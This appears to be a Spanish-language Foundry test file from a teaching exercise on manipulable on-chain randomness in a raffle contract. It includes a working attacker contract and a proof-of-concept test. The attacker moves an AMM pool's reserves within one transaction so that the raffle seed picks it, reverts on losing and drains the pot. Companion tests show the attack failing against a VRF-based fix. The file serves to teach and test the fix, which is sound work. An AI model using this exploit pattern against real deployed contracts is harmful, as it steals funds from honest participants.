// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "../src/sorteo/Sorteo.sol";

// ---------------------------------------------------------------------------
// E4 · Aleatoriedad on-chain y manipulacion de precio
// ---------------------------------------------------------------------------
// El mismo ataque se corre contra las dos versiones del sorteo:
//   - contra SorteoVulnerable, el atacante gana el pozo (punto 4).
//   - contra SorteoFixed, el mismo ataque no gana nunca (punto 5).
//
//   forge test --match-path test/Sorteo.t.sol -vv

/// Lo que el atacante usa de un sorteo: lo cumplen las dos versiones.
interface ISorteo {
    function comprarTicket() external payable;
    function sortear() external;
    function ganador() external view returns (address);
}

// ---------------------------------------------------------------------------
// El contrato atacante
// ---------------------------------------------------------------------------
// En UNA transaccion: mueve el pool, sortea, deshace el swap y verifica que
// gano. Si no gano, revierte todo: lo unico que pierde es gas.
contract Atacante {
    ISorteo public immutable sorteo;
    Pool public immutable pool;
    address public immutable dueno;

    error NoEsDueno();
    error NoGane();
    error TransferenciaFallo();

    constructor(ISorteo _sorteo, Pool _pool) payable {
        sorteo = _sorteo;
        pool = _pool;
        dueno = msg.sender;
    }

    function comprarTicket() external {
        sorteo.comprarTicket{value: 1 ether}();
    }

    function atacar(uint256 montoSwap) external {
        if (msg.sender != dueno) revert NoEsDueno();

        uint256 tokens = pool.comprar{value: montoSwap}(); // 1. mover el pool
        sorteo.sortear();                                  // 2. sortear
        pool.vender(tokens);                               // 3. deshacer el swap
        if (sorteo.ganador() != address(this)) revert NoGane(); // 4. si no gane, revierto

        (bool ok,) = dueno.call{value: address(this).balance}("");
        if (!ok) revert TransferenciaFallo();
    }

    receive() external payable {}
}

// ---------------------------------------------------------------------------
// El mock del VRF
// ---------------------------------------------------------------------------
// En el test hacemos de oraculo. En la red real el numero llega con una prueba
// que nadie puede falsificar.
contract VRFMock is IVRF {
    uint256 public ultimoId;

    function pedirAleatoriedad() external returns (uint256) {
        return ++ultimoId;
    }

    function responder(SorteoFixed sorteo, uint256 aleatorio) external {
        sorteo.recibirAleatoriedad(ultimoId, aleatorio);
    }
}

// ---------------------------------------------------------------------------
// Base comun: escenario y ataque
// ---------------------------------------------------------------------------
abstract contract SorteoBase is Test {
    Pool pool;
    address alice    = makeAddr("alice");
    address atacante = makeAddr("atacante");

    uint256 constant JUGADORES = 11;      // 10 honestos + el atacante
    uint256 constant CAPITAL   = 10 ether;

    ///  10 jugadores honestos y el atacante compran un ticket cada uno.
    ///      Jugando limpio, el atacante tiene 1/11 de chance.
    function _armar(ISorteo sorteo) internal returns (Atacante bot) {
        for (uint256 i = 0; i < JUGADORES - 1; i++) {
            address jugador = makeAddr(string.concat("jugador", vm.toString(i)));
            vm.deal(jugador, 1 ether);
            vm.prank(jugador);
            sorteo.comprarTicket{value: 1 ether}();
        }
        vm.deal(atacante, CAPITAL);
        vm.prank(atacante);
        bot = new Atacante{value: CAPITAL}(sorteo, pool);
        bot.comprarTicket();
    }

    ///  El ataque: probar swaps chicos (0,01 ETH, 0,02 ETH, ...) hasta que
    ///      uno no revierta. Los intentos fallidos no cambian nada.
    function _atacar(Atacante bot) internal returns (bool gano, uint256 intentos) {
        for (uint256 m = 1; m <= 500 && !gano; m++) {
            intentos++;
            vm.prank(atacante);
            try bot.atacar(m * 0.01 ether) {
                gano = true;
            } catch {}
        }
    }
}

// ---------------------------------------------------------------------------
// PoC — la vulnerabilidad (punto 4)
// ---------------------------------------------------------------------------
contract SorteoVulnerableTest is SorteoBase {
    SorteoVulnerable sorteo;

    function setUp() public {
        pool = new Pool{value: 100 ether}();   // 100 ETH / 1.000.000 TKN
        sorteo = new SorteoVulnerable(pool);
    }

    // ── funcionamiento normal ────────────────────────────────────────────

    function test_ComprarTicket_EmiteEvento() public {
        vm.deal(alice, 1 ether);
        vm.expectEmit(true, false, false, true);
        emit SorteoVulnerable.TicketComprado(alice);
        vm.prank(alice);
        sorteo.comprarTicket{value: 1 ether}();
    }

    function test_ComprarTicket_RevierteConMontoIncorrecto() public {
        vm.deal(alice, 2 ether);
        vm.prank(alice);
        vm.expectRevert(SorteoVulnerable.MontoIncorrecto.selector);
        sorteo.comprarTicket{value: 2 ether}();
    }

    // ── el "azar" es predecible ──────────────────────────────────────────

    /// Para cualquier estado del pool, el ganador se calcula antes de sortear.
    function testFuzz_Vulnerable_ElGanadorSePuedePredecir(uint256 swap) public {
        swap = bound(swap, 1, 1_000 ether);
        _armar(ISorteo(address(sorteo)));

        vm.deal(address(this), swap);
        pool.comprar{value: swap}();       // el pool en un estado cualquiera

        uint256 semilla = uint256(keccak256(abi.encodePacked(pool.reservaEth(), pool.reservaTkn())));
        address predicho = sorteo.jugadores(semilla % JUGADORES);

        sorteo.sortear();

        assertEq(sorteo.ganador(), predicho);
    }

    // ── el exploit ───────────────────────────────────────────────────────

    /// El atacante mueve el pool hasta que el ganador sea el, y se lleva el pozo.
    function test_Vulnerable_AtacanteGanaElPozo() public {
        Atacante bot = _armar(ISorteo(address(sorteo)));
        assertEq(address(sorteo).balance, 11 ether);   // pozo: 11 tickets

        (bool gano, uint256 intentos) = _atacar(bot);
        emit log_named_uint("intentos hasta ganar", intentos);
        emit log_named_decimal_uint("ETH final del atacante", atacante.balance, 18);

        assertTrue(gano, "el atacante gana");
        assertEq(sorteo.ganador(), address(bot));
        assertEq(address(sorteo).balance, 0);           // pozo vaciado
        // Puso 10 ETH (1 en el ticket) y se lleva el pozo de 11: ~ +10 ETH.
        assertGt(atacante.balance, CAPITAL + 9.99 ether);
        // El pool queda casi igual: la manipulacion no deja rastro en el precio.
        assertApproxEqRel(pool.reservaEth(), 100 ether, 0.0001e18);
    }
}

// ---------------------------------------------------------------------------
// El fix (punto 5): el mismo test da vuelta el resultado
// ---------------------------------------------------------------------------
contract SorteoFixedTest is SorteoBase {
    SorteoFixed sorteo;
    VRFMock vrf;

    function setUp() public {
        pool = new Pool{value: 100 ether}();   // el pool sigue existiendo, pero el sorteo no lo lee
        vrf = new VRFMock();
        sorteo = new SorteoFixed(vrf);
    }

    // ── el mismo exploit, apuntado al fix ────────────────────────────────

    function test_Fixed_AtacanteNoGana() public {
        Atacante bot = _armar(ISorteo(address(sorteo)));

        (bool gano,) = _atacar(bot);

        assertFalse(gano, "ningun swap hace ganar al atacante");
        assertEq(sorteo.ganador(), address(0));
        assertEq(address(sorteo).balance, 11 ether);              // pozo intacto
        assertEq(address(bot).balance, CAPITAL - 1 ether);        // sigue solo con su ticket
    }

    /// En la tx en que se pide el numero no hay ganador: el ataque revierte siempre.
    function test_Fixed_AtacarRevierte() public {
        Atacante bot = _armar(ISorteo(address(sorteo)));

        vm.prank(atacante);
        vm.expectRevert(Atacante.NoGane.selector);
        bot.atacar(0.1 ether);
    }

    // ── el pool no influye ───────────────────────────────────────────────

    /// Para cualquier swap y cualquier numero del VRF, gana el que dice el VRF.
    function testFuzz_Fixed_ElPoolNoInfluye(uint256 swap, uint256 numeroVRF) public {
        swap = bound(swap, 1, 1_000 ether);
        _armar(ISorteo(address(sorteo)));
        address esperado = sorteo.jugadores(numeroVRF % JUGADORES);

        vm.deal(address(this), swap);
        pool.comprar{value: swap}();       // mover el pool antes de sortear

        sorteo.sortear();
        assertEq(sorteo.ganador(), address(0));   // en la tx del pedido no hay ganador

        vrf.responder(sorteo, numeroVRF);
        assertEq(sorteo.ganador(), esperado);
    }

    // ── la nueva superficie de ataque esta cerrada ───────────────────────

    function test_Fixed_SoloElVRFPuedeResponder() public {
        _armar(ISorteo(address(sorteo)));
        sorteo.sortear();

        vm.prank(atacante);
        vm.expectRevert(SorteoFixed.SoloVRF.selector);
        sorteo.recibirAleatoriedad(1, 10);
    }

    function test_Fixed_NoSePuedeVolverAPedir() public {
        _armar(ISorteo(address(sorteo)));
        sorteo.sortear();

        vm.expectRevert(SorteoFixed.YaSorteado.selector);
        sorteo.sortear();
    }

    function test_Fixed_NoSeVendenTicketsDespuesDeSortear() public {
        _armar(ISorteo(address(sorteo)));
        sorteo.sortear();

        vm.deal(alice, 1 ether);
        vm.prank(alice);
        vm.expectRevert(SorteoFixed.SorteoCerrado.selector);
        sorteo.comprarTicket{value: 1 ether}();
    }
}
